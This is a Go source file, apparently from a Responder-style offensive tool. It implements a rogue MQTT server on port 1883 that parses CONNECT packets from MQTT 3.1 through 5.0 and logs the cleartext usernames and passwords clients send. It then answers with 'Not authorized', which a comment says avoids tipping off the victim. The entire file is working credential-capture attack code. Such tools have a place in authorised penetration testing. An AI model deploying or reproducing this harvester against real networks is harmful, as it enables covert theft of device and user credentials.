package server

import (
	"encoding/binary"
	"fmt"
	"net"
	"time"

	"go-responder/internal/core"
)

// ServeMQTT listens on TCP 1883 and captures MQTT CONNECT credentials
// (username/password, sent in cleartext by the MQTT protocol unless the
// transport itself is TLS).
func ServeMQTT(ifaceIP net.IP) {
	addr := fmt.Sprintf("%s:1883", ifaceIP)
	ln, err := net.Listen("tcp4", addr)
	if err != nil {
		core.LogError("MQTT listen %s - %v (need root?)", addr, err)
		return
	}
	core.LogInfo("MQTT listening on %s:1883", ifaceIP)
	for {
		c, err := ln.Accept()
		if err != nil {
			continue
		}
		go HandleMQTT(c)
	}
}

func HandleMQTT(c net.Conn) {
	defer c.Close()
	c.SetDeadline(time.Now().Add(15 * time.Second))

	// Fixed header: 1 byte packet type/flags + variable-length remaining-length.
	hdr := make([]byte, 1)
	if _, err := c.Read(hdr); err != nil {
		return
	}
	if hdr[0]>>4 != 1 { // not CONNECT
		return
	}
	remaining, err := readMQTTVarint(c)
	if err != nil || remaining <= 0 || remaining > 1<<20 {
		return
	}
	body := make([]byte, remaining)
	if _, err := readFullConn(c, body); err != nil {
		return
	}

	user, pass, ok := ParseMQTTConnect(body)
	if !ok {
		return
	}
	core.LogVerbose("MQTT CONNECT from %s: user=%q", c.RemoteAddr(), user)
	core.SaveCleartext("MQTT", c.RemoteAddr().String(), user, "", pass)

	// Reply CONNACK with "Not authorized" (0x05) to keep clients from
	// assuming a session was established, without tipping off a working login.
	c.Write([]byte{0x20, 0x02, 0x00, 0x05})
}

// ParseMQTTConnect parses an MQTT CONNECT variable header + payload
// (MQTT 3.1/3.1.1/5.0) and extracts the username/password if present.
func ParseMQTTConnect(body []byte) (user, pass string, ok bool) {
	// Variable header: protocol name (len-prefixed string), protocol level (1),
	// connect flags (1), keep-alive (2).
	name, rest, err := readMQTTString(body)
	if err != nil {
		return "", "", false
	}
	if name != "MQTT" && name != "MQIsdp" {
		return "", "", false
	}
	if len(rest) < 4 {
		return "", "", false
	}
	protoLevel := rest[0]
	flags := rest[1]
	rest = rest[4:] // skip protoLevel, flags, keepalive(2)

	hasUser := flags&0x80 != 0
	hasPass := flags&0x40 != 0
	willFlag := flags&0x04 != 0
	willQoS := (flags >> 3) & 0x03
	willRetain := flags&0x20 != 0
	_ = willQoS
	_ = willRetain

	// MQTT 5.0 (protocol level 5) has a CONNECT properties section right
	// after the variable header, before the payload (client ID etc.).
	if protoLevel == 5 {
		_, rest, err = skipMQTT5Properties(rest)
		if err != nil {
			return "", "", false
		}
	}

	// Client ID (always present, first payload field).
	_, rest, err = readMQTTString(rest)
	if err != nil {
		return "", "", false
	}

	if willFlag {
		if protoLevel == 5 {
			_, rest, err = skipMQTT5Properties(rest)
			if err != nil {
				return "", "", false
			}
		}
		_, rest, err = readMQTTString(rest) // will topic
		if err != nil {
			return "", "", false
		}
		_, rest, err = readMQTTBytes(rest) // will message
		if err != nil {
			return "", "", false
		}
	}

	if hasUser {
		user, rest, err = readMQTTString(rest)
		if err != nil {
			return "", "", false
		}
	}
	if hasPass {
		passBytes, _, err2 := readMQTTBytes(rest)
		if err2 == nil {
			pass = string(passBytes)
		}
	}
	if !hasUser && !hasPass {
		return "", "", false
	}
	return user, pass, true
}

func readMQTTString(b []byte) (string, []byte, error) {
	raw, rest, err := readMQTTBytes(b)
	return string(raw), rest, err
}

func readMQTTBytes(b []byte) ([]byte, []byte, error) {
	if len(b) < 2 {
		return nil, nil, fmt.Errorf("short buffer")
	}
	n := int(binary.BigEndian.Uint16(b[:2]))
	if len(b) < 2+n {
		return nil, nil, fmt.Errorf("short buffer")
	}
	return b[2 : 2+n], b[2+n:], nil
}

// skipMQTT5Properties skips an MQTT 5.0 variable-byte-length-prefixed
// properties block, returning the skipped bytes and the remainder.
func skipMQTT5Properties(b []byte) ([]byte, []byte, error) {
	n, consumed, err := decodeMQTTVarintBytes(b)
	if err != nil {
		return nil, nil, err
	}
	b = b[consumed:]
	if len(b) < n {
		return nil, nil, fmt.Errorf("short buffer")
	}
	return b[:n], b[n:], nil
}

func decodeMQTTVarintBytes(b []byte) (value, consumed int, err error) {
	mult := 1
	for i := 0; i < len(b) && i < 4; i++ {
		value += int(b[i]&0x7f) * mult
		consumed++
		if b[i]&0x80 == 0 {
			return value, consumed, nil
		}
		mult *= 128
	}
	return 0, 0, fmt.Errorf("malformed varint")
}

// readMQTTVarint reads an MQTT variable-byte-integer directly off the conn.
func readMQTTVarint(c net.Conn) (int, error) {
	value := 0
	mult := 1
	b := make([]byte, 1)
	for i := 0; i < 4; i++ {
		if _, err := c.Read(b); err != nil {
			return 0, err
		}
		value += int(b[0]&0x7f) * mult
		if b[0]&0x80 == 0 {
			return value, nil
		}
		mult *= 128
	}
	return 0, fmt.Errorf("malformed varint")
}

func readFullConn(c net.Conn, buf []byte) (int, error) {
	total := 0
	for total < len(buf) {
		n, err := c.Read(buf[total:])
		total += n
		if err != nil {
			return total, err
		}
	}
	return total, nil
}
